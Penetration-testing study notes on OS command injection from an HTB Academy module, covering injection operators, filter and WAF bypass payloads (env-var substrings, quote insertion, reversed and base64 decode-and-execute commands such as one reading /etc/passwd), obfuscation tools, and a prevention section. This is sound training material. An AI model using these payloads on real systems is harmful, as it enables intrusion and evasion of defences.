---
title: "Command Injections"
description: "CPTS field notes for HTB Academy module 22, Command Injections: condensed concepts, exact commands and a cheat sheet."
---

## Overview
Covers OS Command Injection end-to-end: what it is and how it fits OWASP's injection taxonomy, detecting it via a basic "host checker" ping utility, the full set of command-chaining operators and how each differs, bypassing front-end-only validation via Burp, identifying and bypassing character blacklists (spaces, slashes, semicolons) and command blacklists (exact-word matching), advanced obfuscation techniques (case manipulation, reversed commands, encoded commands) for WAF evasion, automated evasion tooling (Bashfuscator, Invoke-DOSfuscation), and closes with a full prevention section. Module focuses on **direct/basic** command injection (user input goes straight into a command execution function and the output is returned): advanced topics like blind/indirect injection are deferred to the Whitebox Pentesting 101 module.

## Key Concepts
- **What command injection is**: user-controlled input reaches a function that executes OS commands, without sanitization, letting an attacker append/substitute their own command. OWASP ranks Injection (broadly) as the #3 Top 10 Web App Risk.
- **Injection taxonomy**: OS Command Injection (user input in an OS command), Code Injection (user input in a code-eval function), SQL Injection (user input in a SQL query), XSS/HTML Injection (exact user input displayed on a page): plus many others (LDAP, NoSQL, HTTP Header, XPath, IMAP, ORM injection). The common thread: unsanitized input escapes its intended string boundary and manipulates the parent query/command.
- **Vulnerable functions by language**: PHP: `exec`, `system`, `shell_exec`, `passthru`, `popen`; NodeJS; `child_process.exec`, `child_process.spawn`. Same root cause, different syntax, across virtually every backend language; and not limited to web apps (any binary/thick client passing unsanitized input to a command-exec function is equally vulnerable).
- **Detection approach**: find a feature whose output strongly implies a system command underneath (e.g. a "Host Checker" that pings an IP and returns ping output), then try appending a harmless command (`whoami`) via various operators and see if its output appears alongside the original.
- **Injection operators** (works across virtually any backend language/OS, with one exception):
  - `;` (semicolon): both commands always run, sequentially. **Exception: does not work in Windows CMD** (only works in Windows if the backend uses PowerShell).
  - `\n` (newline, `%0a`): both run; frequently NOT blacklisted since it may be needed inside legitimate payloads.
  - `&` (background, `%26`): both run, second output generally shown first.
  - `|` (pipe, `%7c`): both run, but only the second command's output is shown.
  - `&&` (AND, `%26%26`): both run, but ONLY if the first succeeds (exit code 0).
  - `||` (OR, `%7c%7c`): only the second runs, and ONLY if the first fails (non-zero exit code); useful for forcing your command to run cleanly by deliberately breaking the first one (e.g. omitting an expected IP argument so `ping` errors out, then your command fires).
  - `` `` `` / `$()` (sub-shell): both run; **Linux-only**.
- **Front-end-only validation is trivially bypassed**: if a web app blocks payloads purely via front-end JS/regex (confirmable by checking the Network tab, no request fires when "blocked"), simply intercept a legitimate request with Burp, inject the payload directly into the raw HTTP request, and URL-encode it before sending: the backend never sees the front-end's restriction.
- **Identifying what's filtered**: when a payload gets blocked server-side ("Invalid input"), narrow down whether it's an app-level filter (error shown inline on the page) or a WAF (a different, generic-looking block page, possibly showing your IP/request): then isolate exactly which byte triggered it by testing one character at a time, building the payload back up incrementally (e.g. confirm the IP alone passes, then add just `;`, then just a space, then just the command word).
- **Bypassing blacklisted operators/characters**: if semicolon/`&&`/`||` are blocked, try the newline (`\n`/`%0a`) first since it's often overlooked.
  - **Space bypass**: tabs (`%09`) work identically to spaces in both Linux and Windows argument parsing; `${IFS}` (Linux environment variable, default value = space+tab) substitutes a literal space when referenced; Bash Brace Expansion (`{ls,-la}`) auto-inserts spaces between comma-separated arguments with no literal space character needed.
  - **Slash/other-character bypass (Linux)**: extract a single character from an existing environment variable via substring indexing: `${PATH:0:1}` yields `/` (first char of `$PATH`), `${LS_COLORS:10:1}` can yield `;`; use `printenv` to search for variables containing the exact character you need.
  - **Slash/other-character bypass (Windows)**: CMD: `%HOMEPATH:~6,-11%` (substring slice syntax, start position + negative end offset) can yield `\`; PowerShell; treats a string as a char array, so `$env:HOMEPATH[0]` indexes a single character directly; `Get-ChildItem Env:` lists all env vars to search through.
  - **Character shifting**: find the ASCII character immediately BEFORE your target character (`man ascii`), then `tr` shifts it forward by one position: `echo $(tr '!-}' '"-~'<<<[)` outputs `\` (since `[` is ASCII 91, right before `\` at 92); generalizable to produce any single character without ever typing it literally.
- **Bypassing blacklisted commands (exact-word matching is weak)**: a blacklist that does `strpos($input, 'whoami')` only catches the LITERAL word: trivially defeated by breaking the word up with ignored characters:
  - Single/double quotes inserted mid-word work on BOTH Linux and Windows (`w'h'o'am'i`, `w"h"o"am"i`): **cannot mix quote types, and the count of quotes must be even**.
  - Linux-only: backslash or positional parameter `$@` inserted mid-word (`who$@ami`, `w\ho\am\i`): count does NOT need to be even here.
  - Windows-only: caret `^` inserted mid-word (`who^ami`) works in CMD.
- **Advanced obfuscation (for WAFs/stronger filters)**:
  - **Case manipulation**: Windows CMD/PowerShell are case-insensitive by default (`WhOaMi` just works): Linux/Bash is case-sensitive, so instead pipe/substitute a mixed-case string through a case-folding mechanism at runtime, e.g. `$(tr "[A-Z]" "[a-z]"<<<"WhOaMi")` or `$(a="WhOaMi";printf %s "${a,,}")`, so the literal blacklisted lowercase word never appears in the submitted payload; remember to also avoid filtered characters (e.g. swap the space for a tab) within the obfuscation command itself, or the whole payload still gets blocked for an unrelated reason.
  - **Reversed commands**: reverse the target word (`echo 'whoami' | rev` -> `imaohw`) and submit a command that reverses it back and executes it in a sub-shell at runtime: Linux: `$(rev<<<'imaohw')`; Windows PowerShell: `iex "$('imaohw'[-1..-20] -join '')"`. The literal blacklisted word never appears in transit.
  - **Encoded commands**: base64 (or hex via `xxd`) encode the FULL payload (including any filtered characters), then submit a decode-and-execute wrapper: Linux: `bash<<<$(base64 -d<<<<b64string>)` (uses `<<<` instead of a pipe, itself often filtered); Windows: base64 must be UTF-16LE encoded first (`[Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('whoami'))`, or on Linux via `iconv -f utf-8 -t utf-16le | base64`), then decoded+executed via `iex "$([System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String('<b64string>')))"`. If `bash`/`base64` themselves are blacklisted words, apply the earlier character-insertion bypass to them too, or substitute `sh`/`openssl`/`xxd`.
- **Evasion tools**: **Bashfuscator** (Linux): clone + install, then `./bashfuscator -c '<command>'` generates an obfuscated payload; default run picks random techniques and can balloon to huge (100s of thousands+) characters, so use `-s 1 -t 1 --no-mangling --layers 1` for a short, simple, single-layer output; test locally with `bash -c '<payload>'` before using it against a target. **Invoke-DOSfuscation** (Windows); interactive PowerShell module; `SET COMMAND <cmd>` then choose a technique (e.g. `ENCODING`) to get an obfuscated CMD-compatible one-liner using environment-variable substring tricks; runnable on Linux too via `pwsh` if no Windows VM is available (installed by default on PwnBox).
- **Generalized injection-character reference across vuln classes**: SQLi (`' ; -- /* */`), Command Injection (`; &&`), LDAP Injection (`* ( ) & |`), XPath Injection (`' or and not substring concat count`), OS Command Injection (`; & |`), Code Injection (`' ; -- /* */ $() ${} #{} %{} ^`), Directory Traversal (`../ ..\ %00`), Object Injection (`; & |`), XQuery Injection (`' ; -- /* */`), Shellcode Injection (`\x \u %u %n`), Header Injection (`\n \r\n \t %0d %0a %09`): useful mental checklist when testing an unfamiliar injection point, though incomplete and environment-dependent.
- **Prevention: avoid system-exec functions**: prefer language built-ins over shelling out; e.g. PHP's `fsockopen()` instead of `system("ping ...")` for a host-liveness check; eliminates the injection surface entirely rather than trying to sanitize around it. If no built-in alternative exists, never use raw user input in the exec call; validate and sanitize first, and minimize use of these functions overall.
- **Prevention: input validation**: enforce expected format both front-end AND back-end (front-end alone is cosmetic); PHP's `filter_var($input, FILTER_VALIDATE_IP)` for standard formats, `preg_match()`-based regex for custom ones; NodeJS equivalents (`is-ip` npm package, or a hand-written regex) usable both client- and server-side.
- **Prevention: input sanitization**: always applied AFTER validation (validation can still fail, e.g. a buggy regex); strip all non-necessary special characters rather than blacklisting known-bad words/chars. PHP: `preg_replace('/[^A-Za-z0-9.]/', '', $input)` (whitelist alphanumerics + dot for an IP field). JS: `.replace(/[^A-Za-z0-9.]/g, '')`. NodeJS: `DOMPurify.sanitize()`. If all special characters must be permitted (e.g. free-text comments), PHP's `escapeshellcmd()` filter or JS's `escape()` can help; but character-escaping alone is a weaker defense, as this module's entire bypass catalog demonstrates.
- **Prevention: server configuration hardening checklist**: enable a WAF (built-in like Apache `mod_security`, plus/instead an external one, Cloudflare, Fortinet, Imperva); run the web server process under least privilege (e.g. `www-data`, never root); disable dangerous functions outright (`disable_functions=system,...` in php.ini); restrict the app's filesystem scope (`open_basedir` in PHP); reject double-encoded requests and non-ASCII characters in URLs; avoid outdated/vulnerable libraries and modules (e.g. PHP CGI). None of this replaces secure coding; layered defense plus ongoing penetration testing is the realistic posture, since any single insecure line in a large codebase can reintroduce the vulnerability.

## Tools & Commands
Official module cheatsheet, extended with commands demonstrated across all 12 sections:

### Injection Operators

```
127.0.0.1; whoami                          # semicolon -- both run (NOT in Windows CMD, works in PowerShell)
127.0.0.1%0a whoami                        # newline -- both run, often not blacklisted
127.0.0.1 & whoami                         # background -- both run, 2nd output usually shown first
127.0.0.1 | whoami                         # pipe -- only 2nd output shown
127.0.0.1 && whoami                        # AND -- both run only if 1st succeeds
|| whoami                                  # OR -- 2nd only runs if 1st fails (deliberately break the 1st command)
127.0.0.1 `whoami`                         # sub-shell (backticks) -- Linux only
127.0.0.1 $(whoami)                        # sub-shell -- Linux only
```

### Bypassing Space Filters

```
127.0.0.1%0a%09whoami                      # tabs instead of spaces
127.0.0.1%0a${IFS}whoami                   # $IFS env var (default = space+tab)
127.0.0.1%0a{ls,-la}                       # bash brace expansion -- auto-inserts spaces
```

### Bypassing Slash/Char Filters (Linux)

```
echo ${PATH:0:1}                            # -> / (env var substring extraction)
echo ${LS_COLORS:10:1}                      # -> ; (same technique, different var/offset)
printenv                                     # list all env vars to search for useful characters
```

### Bypassing Slash/Char Filters (Windows)

```
echo %HOMEPATH:~6,-11%                      # CMD substring slice -> \
$env:HOMEPATH[0]                            # PowerShell char-array indexing -> \
Get-ChildItem Env:                          # list all env vars (PowerShell)
```

### Character Shifting (Linux)

```
man ascii                                   # find the char immediately before your target in the ASCII table
echo $(tr '!-}' '"-~'<<<[)                  # shifts [ (91) forward by 1 -> \ (92)
```

### Bypassing Blacklisted Commands

```
w'h'o'am'i                                  # quote insertion -- Linux & Windows, quote count must be even, no mixing types
w"h"o"am"i                                  # double-quote variant
who$@ami                                    # Linux only -- positional parameter, count doesn't need to be even
w\ho\am\i                                   # Linux only -- backslash insertion
```

### Advanced Obfuscation -- Case Manipulation

```
$(tr "[A-Z]" "[a-z]"<<<"WhOaMi")            # case-fold at runtime (avoid using filtered chars like space -- swap for %09)
$(a="WhOaMi";printf %s "${a,,}")            # alternate case-folding technique
WhOaMi                                      # Windows CMD/PowerShell -- natively case-insensitive, no trick needed
```

### Advanced Obfuscation -- Reversed Commands

```
echo 'whoami' | rev                         # -> imaohw
$(rev<<<'imaohw')                           # Linux -- reverse back and execute in a sub-shell
"whoami"[-1..-20] -join ''                  # PowerShell -- reverse a string
iex "$('imaohw'[-1..-20] -join '')"         # PowerShell -- reverse back and execute
```

### Advanced Obfuscation -- Encoded Commands

```
echo -n 'cat /etc/passwd | grep 33' | base64              # encode the full payload (avoids filtered chars entirely)
bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==)  # decode + execute (uses <<< instead of a filtered pipe)
[Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('whoami'))   # Windows: UTF-16LE base64 encode
echo -n whoami | iconv -f utf-8 -t utf-16le | base64        # same encoding, done from Linux
iex "$([System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String('dwBoAG8AYQBtAGkA')))"  # decode + execute
```

### Evasion Tools

```
git clone https://github.com/Bashfuscator/Bashfuscator && cd Bashfuscator
pip3 install setuptools==65 && python3 setup.py install --user
./bashfuscator/bin/bashfuscator -c 'cat /etc/passwd' -s 1 -t 1 --no-mangling --layers 1   # short single-layer obfuscated payload
bash -c '<obfuscated payload>'              # test locally before using against a target

git clone https://github.com/danielbohannon/Invoke-DOSfuscation.git
Import-Module .\Invoke-DOSfuscation.psd1
Invoke-DOSfuscation
# SET COMMAND type C:\Users\htb-student\Desktop\flag.txt
# then: encoding -> 1  (produces an obfuscated CMD one-liner using env-var substring tricks)
```

### Prevention (defender-side code patterns)

```
filter_var($_GET['ip'], FILTER_VALIDATE_IP)                              # PHP: built-in IP format validation
preg_replace('/[^A-Za-z0-9.]/', '', $_GET['ip'])                         # PHP: whitelist-sanitize to alphanumerics + dot
escapeshellcmd($input)                                                    # PHP: escape special chars (weaker than sanitization)
DOMPurify.sanitize(ip)                                                    # NodeJS: sanitize
disable_functions=system,exec,shell_exec,passthru,popen                  # php.ini: disable dangerous functions
open_basedir = '/var/www/html'                                            # php.ini: restrict filesystem scope
```

## Enumeration
Find a feature whose output implies an underlying system command (host checker/ping, file conversion, network diagnostic tools), then test with a harmless appended command via each injection operator, checking the Network tab to rule out front-end-only validation before assuming the backend is actually filtering.

## Exploitation / Technique Walkthrough
1. Identify a likely command-backed feature; test a baseline input to confirm expected behavior.
2. Try basic injection operators (`;`, `&&`, `||`, newline) appending a harmless command (`whoami`).
3. If blocked client-side only, bypass via Burp Repeater with URL-encoding.
4. If blocked server-side, isolate exactly which element (operator / space / command word) triggers it by reducing the payload to one character/word at a time.
5. Bypass space filters (tabs, `${IFS}`, brace expansion), then other blacklisted characters (env-var substring extraction, character shifting).
6. Bypass command-word blacklists via quote/backslash/caret insertion if the filter does exact-string matching.
7. Escalate to advanced obfuscation (case folding, command reversal, base64/hex encoding) if facing a WAF or stronger filter; fall back to automated tools (Bashfuscator/Invoke-DOSfuscation) for the toughest filters.
8. Once a working injected command executes, escalate to a full web shell/reverse shell for interactive access.

## Privilege Escalation Notes
Command injection RCE typically lands a web-server-user shell (e.g. `www-data`); proceed to **Linux Privilege Escalation** (25) / **Windows Privilege Escalation** (26) from there.

## Cheat Sheet / Quick Reference
- Try operators in this rough order of likelihood to survive a filter: `;` -> newline (`%0a`, often overlooked) -> `&&`/`||` -> sub-shell (Linux only).
- `||` with a deliberately-broken first command (e.g. no IP supplied) gives the cleanest single-command output.
- Space blocked? Try tabs (`%09`) first, then `${IFS}`, then brace expansion.
- Need a slash/semicolon/other char without typing it? Pull a substring from an existing env var (`${PATH:0:1}`, `printenv` to search).
- Command word blocked? Insert quotes (even count, same type) or, Linux-only, backslashes/`$@` (any count) mid-word.
- `;` fails against a Windows target specifically -> try PowerShell instead of CMD, or switch operators entirely.
- Windows commands are case-insensitive by default: case manipulation bypasses are a Linux-specific technique.
- When obfuscating, double-check your own obfuscation command doesn't itself contain a still-filtered character (e.g. a stray space): a common reason a "correct" bypass still gets blocked.

## Related HTB Machines / Labs
- Module's own Host Checker exercise (unfiltered, then progressively filtered) across most sections.
- Module's own Skills Assessment: file manager web app pentest: detect and exploit command injection while evading filters in place.

## Gotchas & Lessons Learned
- The semicolon operator silently fails specifically against Windows CMD (but not PowerShell): don't conclude a target is unexploitable just because `;` didn't work; check which shell is actually running the command.
- A blacklist that does literal substring matching (`strpos($input, 'whoami')`) is defeated by ANY character inserted mid-word: this is a far weaker defense than it looks, and worth calling out specifically in a report.
- Don't test an obfuscated/encoded payload against the target before confirming it works in a local shell first: if it fails, you won't know whether the obfuscation itself is broken or the target's filter caught something else.
- Automated obfuscation tools (Bashfuscator) can produce payloads over a million characters by default: always constrain with flags (`-s`/`-t`/`--layers`) for something a web form/URL can realistically carry.
